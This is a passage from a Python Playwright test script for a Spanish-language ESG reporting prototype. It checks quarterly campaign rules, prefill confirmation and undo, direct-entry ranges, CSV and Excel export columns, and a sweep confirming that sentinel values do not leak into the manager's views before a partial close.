        ('Logística Atlántica', 'env-ghg-total'): ('Derivado', 'Introducido directamente, sin desglose')}
check('F6 export: "Tipo de dato" and "Origen del valor" columns, one case of each origin', all(got.get(k) == v for k, v in want.items()), str({k: got.get(k) for k in want}))
allt = ' '.join(str(c) for r in rws for c in r if c is not None)
check('F6 export: no rows the manager cannot see (draft company, pending prefills)', 'Industrias Metálicas del Norte' not in allt and 'pendiente de confirmar' not in allt.lower(), '')
fn, cb = save(p, '[data-a=download][data-f2=csv]'); hdr = cb.decode('utf-8-sig').split('\r\n')[0]
check('F6 export CSV carries both columns', 'Tipo de dato' in hdr and 'Origen del valor' in hdr, hdr[:200])
p.evaluate("document.querySelector('.top [data-a=lang][data-v=en]').click()"); p.wait_for_timeout(150)
fn, cb = save(p, '[data-a=download][data-f2=csv]'); txt_en = cb.decode('utf-8-sig')
check('F6 export in English: "Data type" / "Value origin" and translated origins', 'Data type' in txt_en.split('\r\n')[0] and 'Value origin' in txt_en.split('\r\n')[0] and 'Entered directly, without breakdown' in txt_en and 'Calculated from quarters and corrected' in txt_en, '')
check('F6 page errors (export origin)', not p.errs, p.errs)
p.context.close()

# ---------- 26. "T1–T3, sin T4": the Q4 campaign disappears in the three roles and comes back intact ----------
p = mkp()
def q4_seen():
    out = {}
    role5(p, 'part'); nav5(p, 'list'); out['part list'] = p.locator('[data-a=openq][data-v=Q4]').count() > 0
    p.select_option('#pcSel', 'c3'); nav5(p, 'list'); out['part c3 row'] = txt(p, 'tr[data-a=openq][data-v=Q4]') if p.locator('tr[data-a=openq][data-v=Q4]').count() else ''
    p.select_option('#pcSel', 'c1')
    role5(p, 'gest'); nav5(p, 'camp'); out['gest camp'] = p.locator('[data-a=opencamp][data-v=Q4]').count() > 0
    nav5(p, 'data'); out['gest sel'] = p.locator('[data-f=gcamp] option[value=Q4]').count() > 0
    role5(p, 'sfira'); nav5(p, 'queue'); out['sfira sel'] = p.locator('[data-f=scamp] option[value=Q4]').count() > 0
    out['sfira badge'] = txt(p, '.nav [data-v=queue] .bdg, .nav [data-v=queue] .n') if p.locator('.nav [data-v=queue] .bdg, .nav [data-v=queue] .n').count() else ''
    role5(p, 'part'); openq(p); goq5(p, 'org-employees-fte'); out['prefill'] = p.locator('#in-org-employees-fte').input_value()
    return out
before = q4_seen()
role5(p, 'sfira'); nav5(p, 'cat'); click(p, '[data-a=cattab][data-v=rules]'); click(p, '[data-a=rq4][data-v="0"]'); fx = txt(p, '#rqfx')
off = q4_seen()
role5(p, 'sfira'); nav5(p, 'cat'); click(p, '[data-a=rq4][data-v="1"]')
after = q4_seen()
hidden = not any(off[k] for k in ['part list', 'gest camp', 'gest sel', 'sfira sel']) and off['part c3 row'] == '' and off['prefill'] == ''
check('F6 without Q4: campaign hidden in the three roles, not used to derive; one-line effect shown', hidden and 'no se ofrece en ningún rol' in fx, f'{off} · {fx!r}')
check('F6 back to T1–T4: everything reappears intact', after == before and before['part list'] and 'Validado' in before['part c3 row'] and before['prefill'] == '418', f'{before} vs {after}')
check('F6 page errors (Q4 toggle)', not p.errs, p.errs)
p.context.close()

# ---------- 27. closing rules: defaults by nature and type; stacked blocks on phones ----------
p = mkp(); role5(p, 'sfira'); nav5(p, 'cat'); click(p, '[data-a=cattab][data-v=rules]')
def rrow(c): return txt(p, f'tr[data-rule="{c}"] td.rdef'), [o for o in p.locator(f'tr[data-rule="{c}"] select[data-f=rinst] option').all_inner_texts()]
cases = {'soc-survey-response-rate': 'Informar de nuevo', 'gov-ungc-violations': 'Sí en algún trimestre', 'env-fossil-active': 'Último (T4)', 'org-nace-section': 'Último (T4)',
         'env-ghg-scope1': 'Suma', 'org-employees-fte': 'Último (T4)', 'org-employees-fte-average': 'Media', 'env-ghg-total': 'Por fórmula'}
res = {c: rrow(c) for c in cases}
ok = all(res[c][0].strip() == v for c, v in cases.items()) and res['env-ghg-total'][1] == [] and 'Sí en algún trimestre' in res['gov-ungc-violations'][1] and 'Suma' not in res['gov-ungc-violations'][1] and 'Media' not in res['org-nace-section'][1]
check('F6 default rule by nature and type (% flow → report, yes/no flow → any, stocks → last, derived → formula, no dropdown)', ok, str({c: res[c][0] for c in res}))
check('F6 rules table is a fixed-column table on desktop', p.locator('.rtbl thead').is_visible(), '')
p.context.close()
p = mkp(390, 844); role5(p, 'sfira'); nav5(p, 'cat'); click(p, '[data-a=cattab][data-v=rules]')
ov = p.evaluate("()=>{const w=document.querySelector('.rtw');return [w.scrollWidth,w.clientWidth,document.documentElement.scrollWidth,innerWidth,getComputedStyle(document.querySelector('.rtbl thead')).display]}")
check('F6 rules table at 390 px: stacked blocks, no inner horizontal overflow', ov[0] <= ov[1] and ov[2] <= ov[3] and ov[4] == 'none', str(ov))
p.screenshot(path=ALT + 'prototipo/shots/m-108-closing-rules-blocks.png')
p.context.close()

# ================= fase 7 additions =================
def es_val(x): return (f'{x:.6f}'.rstrip('0').rstrip('.')).replace('.', ',')
# ---------- 28. T1/T4: one cumulative for reference and plausibility; a hidden Q4 never feeds a figure ----------
p = mkp(); openq(p); goq5(p, 'soc-injuries')
r_ = txt(p, '#qref-soc-injuries'); typ5(p, 'soc-injuries', '7'); c7 = txt(p, '#coh-soc-injuries')
check('T1 reference and plausibility use the same T1–T4 cumulative (auditor case: 7 < 10 warns)', f'acumulado T1–T4 = {CUM4}' in r_ and f'(7) es menor que el acumulado de T1–T4 ({CUM4})' in c7, f'{r_[:80]!r} | {c7[:100]!r}')
role5(p, 'sfira'); nav5(p, 'cat'); click(p, '[data-a=cattab][data-v=rules]'); click(p, '[data-a=rq4][data-v="0"]')
role5(p, 'part'); openq(p)
REV3 = h1('fin-revenue'); goq5(p, 'fin-revenue'); rr = txt(p, '#qref-fin-revenue')
goq5(p, 'org-employees-fte'); rf = txt(p, '#qref-org-employees-fte')
goq5(p, 'soc-injuries'); ri = txt(p, '#qref-soc-injuries'); typ5(p, 'soc-injuries', str(int(sum(inj3)))); ci = txt(p, '#coh-soc-injuries')
check('T4 without Q4 the references read T1–T3 only (revenue, headcount, injuries)', 'acumulado T1–T3 = 64,3 M EUR' in rr and abs(REV3 - 64.3e6) < 5e4 and 'último trimestre validado (T3) = 417 FTE' in rf and Q1['T3 2026']['org-employees-fte'] == 417
      and f'acumulado T1–T3 = {int(sum(inj3))}' in ri and 'T4' not in ri.split('Regla')[0] and ci == '', f'{rr[:70]!r} {rf[:80]!r} {ri[:60]!r} {ci!r}')
check('T1/T4 page errors', not p.errs, p.errs)
p.context.close()

# ---------- 29. T2: the accepted range of each direct entry is the formula's ----------
p = mkp(); openq(p); res = {}
def dir_try(host, code, vals):
    goq5(p, host)
    if not p.locator(f'#in-{code}').count(): click(p, f'[data-a=diron][data-c="{code}"]')
    for v in vals:
        typ5(p, code, v); res[(code, v)] = 'err' if 'm-err' in (p.locator(f'#msg-{code}').get_attribute('class') or '') else 'ok'
dir_try('soc-pay-hourly-female', 'soc-pay-gap-unadjusted', ['-3', '-100', '100', '-101', '101'])
dir_try('soc-turnover-fte', 'soc-turnover-rate', ['150', '0', '-1'])
dir_try('gov-board-male', 'gov-board-female-share', ['100', '101', '-1'])
dir_try('env-ghg-scope3', 'env-ghg-total', ['0', '-1'])
want = {('soc-pay-gap-unadjusted', '-3'): 'ok', ('soc-pay-gap-unadjusted', '-100'): 'ok', ('soc-pay-gap-unadjusted', '100'): 'ok', ('soc-pay-gap-unadjusted', '-101'): 'err', ('soc-pay-gap-unadjusted', '101'): 'err',
        ('soc-turnover-rate', '150'): 'ok', ('soc-turnover-rate', '0'): 'ok', ('soc-turnover-rate', '-1'): 'err', ('gov-board-female-share', '100'): 'ok', ('gov-board-female-share', '101'): 'err',
        ('gov-board-female-share', '-1'): 'err', ('env-ghg-total', '0'): 'ok', ('env-ghg-total', '-1'): 'err'}
check('T2 direct-entry ranges follow the formula / catalogue (gap −100…100 %, turnover ≥ 0, shares 0…100 %, totals ≥ 0)', res == want, str({k: v for k, v in res.items() if want.get(k) != v}))
goq5(p, 'soc-pay-hourly-female'); typ5(p, 'soc-pay-gap-unadjusted', '-3'); gv = txt(p, '#dlv-soc-pay-gap-unadjusted')
check('T2 a negative pay gap entered directly is shown as such', near_es(gv, -3) or '−3' in gv, gv)
p.context.close()

# ---------- 30. T3: removing a direct entry reverts only the one-step "not available"; derived left empty need an explicit OK ----------
p = mkp(); openq(p); goq5(p, 'env-ghg-scope3')
click(p, '[data-a=diron][data-c=env-ghg-total]'); typ5(p, 'env-ghg-total', '50000'); click(p, '[data-a=dirna][data-c=env-ghg-total]')
na1 = p.locator('#in-env-ghg-scope3').is_disabled(); click(p, '[data-a=diroff][data-c=env-ghg-total]')
back = (p.locator('#in-env-ghg-scope3').is_enabled(), p.locator('#in-env-ghg-scope3').input_value(), p.locator('.qcard input[data-f=na][data-c="env-ghg-scope3"]').is_checked())
check('T3 one-step "not available" is undone with the direct entry (source empty and pending again)', na1 and back == (True, '', False), f'{na1} {back}')
p.check('.qcard input[data-f=na][data-c="env-ghg-scope3"]'); p.wait_for_timeout(80); p.fill('#nar-env-ghg-scope3', 'No se calcula'); p.dispatch_event('#nar-env-ghg-scope3', 'change')
click(p, '[data-a=diron][data-c=env-ghg-total]'); typ5(p, 'env-ghg-total', '50000'); click(p, '[data-a=diroff][data-c=env-ghg-total]')
kept = p.locator('.qcard input[data-f=na][data-c="env-ghg-scope3"]').is_checked() and p.locator('#nar-env-ghg-scope3').input_value() == 'No se calcula'
check('T3 a "not available" marked by hand is kept when the direct entry is removed', kept, '')
click(p, '[data-a=fill]'); goq5(p, 'soc-fte-change-ma'); p.fill('#cm-soc-fte-change-ma', 'Compra de una filial en 2026.'); p.dispatch_event('#cm-soc-fte-change-ma', 'input'); p.dispatch_event('#cm-soc-fte-change-ma', 'change')
click(p, '[data-a=submitdlg]')
if p.locator('[data-a=pfall]').count(): click(p, '[data-a=pfall]')
dt = p.locator('.dlg').inner_text(); d0 = p.locator('[data-a=dosubmit]').is_disabled()
p.check('.dlg input[data-f=suback]'); p.wait_for_timeout(120); d1 = p.locator('[data-a=dosubmit]').is_disabled()
check('T3 draft: summary says which derived stay empty and why, and asks for an explicit OK', 'Emisiones totales de GEI quedará sin valor: falta Emisiones de GEI de alcance 3, marcado como no disponible' in dt and d0 and not d1, f'{d0} {d1} {dt[:160]!r}')
click(p, '[data-a=dosubmit]')
role(p, 'sfira'); nav(p, 'queue'); click(p, 'button[data-a=opensub][data-c=c1]'); click(p, '[data-a=dec][data-c=env-ghg-scope1][data-v=ret]'); p.fill('#rd-env-ghg-scope1', 'Revise el alcance 1.'); p.dispatch_event('#rd-env-ghg-scope1', 'input')
click(p, '[data-a=retdlg]'); click(p, '[data-a=doret]')
role(p, 'part'); openq(p); goq5(p, 'env-ghg-scope1'); typ5(p, 'env-ghg-scope1', es_val(y1['env-ghg-scope1'] * 1.01))
click(p, '[data-a=submitdlg]'); dt = p.locator('.dlg').inner_text(); d0 = p.locator('[data-a=dosubmit]').is_disabled()
p.check('.dlg input[data-f=suback]'); p.wait_for_timeout(120); d1 = p.locator('[data-a=dosubmit]').is_disabled()
check('T3 returned: the same explicit OK is required on resubmission', 'quedará sin valor' in dt and d0 and not d1, f'{d0} {d1}')
check('T3 page errors', not p.errs, p.errs)
p.context.close()

# ---------- 31. T5: sample values do not confirm prefills; moving on confirms visibly and can be undone ----------
p = mkp(); openq(p); click(p, '[data-a=fill]'); goq5(p, 'org-employees-fte')
still = p.locator('#st-org-employees-fte .si-pfp').count() == 1 and 'Pendiente de confirmar' in txt(p, '#qref-org-employees-fte')
role5(p, 'sfira'); nav5(p, 'log'); lg0 = sum(1 for x in p.locator('.tw tbody tr').all_inner_texts() if 'Calculado desde trimestres confirmado' in x and 'Industrias' in x)
check('T5 "Rellenar con ejemplo" leaves prefills pending and logs no confirmation', still and lg0 == 0, f'{still} {lg0}')
role5(p, 'part'); openq(p); goq5(p, 'org-employees-fte'); p.locator('#in-org-employees-fte').focus(); p.keyboard.press('Enter'); p.wait_for_timeout(200)
tt_ = txt(p, '#toast'); cur = txt(p, '.qcard .qmeta .cd')
check('T5 Enter on an unedited prefill = Continuar, with a visible notice and Undo', f'Confirmado el valor calculado desde trimestres: {int(E_LAST)} FTE' in tt_ and 'Deshacer' in tt_ and cur != 'org-employees-fte', f'{tt_!r} {cur}')
click(p, '#toast [data-a=pfundo]'); goq5(p, 'org-employees-fte'); und = p.locator('#st-org-employees-fte .si-pfp').count() == 1
role5(p, 'sfira'); nav5(p, 'log'); lg = p.locator('.tw').inner_text()
check('T5 audit: "confirmado al continuar", then the undo', und and 'confirmado al continuar' in lg and 'Confirmación deshecha' in lg, f'{und}')
p.context.close()

# ---------- 32. "any" rule with data: a yes/no flow asked every quarter (UN Global Compact violations) ----------
QB = [False, True, False, False]    # sample data: c1 reports a violation in Q2 only; Q4 validated "no"
p = mkp(); openq(p); goq5(p, 'gov-ungc-violations')
qr_ = txt(p, '#qref-gov-ungc-violations'); yes_on = p.locator('.qcard [data-a=yn][data-v="1"]').get_attribute('aria-pressed')
check('F7 any-rule prefill with data: "yes" if any validated quarter said yes', any(QB) and '«sí» en algún trimestre de T1–T4 = Sí' in qr_ and 'Pendiente de confirmar' in qr_ and yes_on == 'true', f'{qr_[:120]!r} {yes_on}')
click(p, '[data-a=pfok][data-c=gov-ungc-violations]'); oc = txt(p, '#or-gov-ungc-violations')
click(p, '.qcard [data-a=yn][data-v="0"]'); oc2 = txt(p, '#or-gov-ungc-violations')
check('F7 any-rule prefill confirmed, then corrected to "no"', 'confirmado' in oc and 'corregido' in oc2, f'{oc!r} {oc2!r}')
role5(p, 'sfira'); nav5(p, 'cat'); click(p, '[data-a=cattab][data-v=rules]'); rd = txt(p, 'tr[data-rule="gov-ungc-violations"] td.rdef')
check('F7 any-rule is the default of a yes/no flow in the rules table', rd.strip() == 'Sí en algún trimestre', rd)
p.context.close()

# ---------- 33. leak sweep with sentinels entered as a CONFIRMED and as a CORRECTED prefill ----------
p = mkp(); role5(p, 'sfira'); nav5(p, 'cat'); click(p, '[data-a=cattab][data-v=rules]'); p.select_option('[data-f=rinst][data-c=org-employees-fte]', 'avg'); p.wait_for_timeout(120)
role5(p, 'part'); openq(p); goq5(p, 'org-employees-fte'); click(p, '[data-a=pfok][data-c=org-employees-fte]')
conf_ok = 'confirmado' in txt(p, '#or-org-employees-fte') and p.locator('#in-org-employees-fte').input_value() == '415,75'
goq5(p, 'org-employees-fte-average'); typ5(p, 'org-employees-fte-average', '777777'); corr_ok = 'corregido' in txt(p, '#or-org-employees-fte-average')
SENTS = [re.compile(r'415[.,]75'), re.compile(r'777[.,   ]?777')]; hits = []
role(p, 'gest')
def scan7(where):
    t_ = p.locator('body').inner_text() + p.content()
    for k, S_ in enumerate(SENTS):
        if S_.search(t_): hits.append((where, k))
for v in ['home', 'port', 'camp', 'data', 'dash', 'plans', 'exp']: nav(p, v); scan7(v)
nav(p, 'data')
for f in ['F1', 'F2']:
    click(p, f'[data-a=gdfund][data-v={f}]'); scan7('data ' + f)
    for cell in p.locator('[data-a=cell][data-c=c1]').all(): cell.click(); p.wait_for_timeout(30); scan7('cell'); click(p, '[data-a=pclose]')
nav(p, 'dash'); ex = []
for tab in ['esg', 'env', 'soc', 'gov']:
    click(p, f'[data-a=dbtab][data-v={tab}]')
    for d in p.locator('[data-a=dbdata]').all(): d.click(); p.wait_for_timeout(20)
    scan7('dash ' + tab); r = save(p, '[data-a=dltab]'); r and ex.append(r)
nav(p, 'exp')
for f in ['F1', 'F2']:
    click(p, f'[data-a=gdfund][data-v={f}]')
    for fm in ['xlsx', 'csv']: r = save(p, f'[data-a=download][data-f2={fm}]'); r and ex.append(r)
for fn, data in ex:
    t_ = all_text_of(fn, data)
    for k, S_ in enumerate(SENTS):
        if S_.search(t_): hits.append(('export ' + fn, k))
nav(p, 'camp'); click(p, 'button[data-a=opencamp][data-v=A26]'); click(p, '[data-a=pcdlg][data-c=c1]'); click(p, '[data-a=dopc]')
nav(p, 'data'); click(p, '[data-a=gdfund][data-v=F1]'); pos = bool(SENTS[1].search(p.locator('body').inner_text()))
check('F7 leak sweep · confirmed (415,75) and corrected (777.777) prefill sentinels never reach the manager before a partial close', conf_ok and corr_ok and not hits and len(ex) >= 8 and pos, f'conf {conf_ok} corr {corr_ok} hits {hits[:6]} exports {len(ex)} positive-control {pos}')
p.context.close()
